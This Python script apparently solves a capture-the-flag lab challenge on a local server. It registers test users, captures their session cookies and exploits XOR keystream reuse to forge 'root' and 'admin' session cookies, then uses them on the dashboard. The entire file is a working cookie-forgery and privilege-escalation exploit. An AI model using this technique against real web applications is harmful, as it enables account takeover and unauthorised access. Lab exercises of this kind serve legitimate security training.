#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the crypto exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from base64 import urlsafe_b64encode, urlsafe_b64decode
from urllib.request import urlopen, Request
from socket import socket
from re import search

urlopen(Request("http://localhost:8080/challenge10/register", data=b'username=test&password=test'))
urlopen(Request("http://localhost:8080/challenge10/register", data=b'username=testtest&password=test'))

s = socket()
s.connect(("127.0.0.1", 8080))
s.sendall(b'''POST /challenge10/login HTTP/1.1\r
Host: localhost:8080\r
Content-Length: 27\r
\r
username=test&password=test''')
data = s.recv(8192)
cookie1 = urlsafe_b64decode(search(rb'session=(.*?);', data).group(1))
print(cookie1.hex(), len(cookie1))
s.close()

s = socket()
s.connect(("127.0.0.1", 8080))
s.sendall(b'''POST /challenge10/login HTTP/1.1\r
Host: localhost:8080\r
Content-Length: 31\r
\r
username=testtest&password=test''')
data = s.recv(8192)
cookie2 = urlsafe_b64decode(search(rb'session=(.*?);', data).group(1))
print(cookie2.hex(), len(cookie2))
s.close()

key = bytes([cookie1[4+i] ^ x for i, x in enumerate(b'test')])
encrypt = bytes([key[i] ^ x for i, x in enumerate(b'root')])
cookie3 = urlsafe_b64encode(cookie1[:4] + encrypt).decode()
print(urlopen(Request("http://localhost:8080/challenge10/dashboard", headers={"Cookie": "session=" + cookie3})).read().decode())
print("root session=" + cookie3)

key = bytes([cookie2[4+i] ^ x for i, x in enumerate(b'testtest')])
encrypt = bytes([key[i] ^ x for i, x in enumerate(b'admin')])
cookie3 = urlsafe_b64encode(cookie1[:4] + encrypt).decode()
urlopen(Request("http://localhost:8080/challenge10/dashboard", headers={"Cookie": "session=" + cookie3})).read().decode()
print("admin session=" + cookie3)
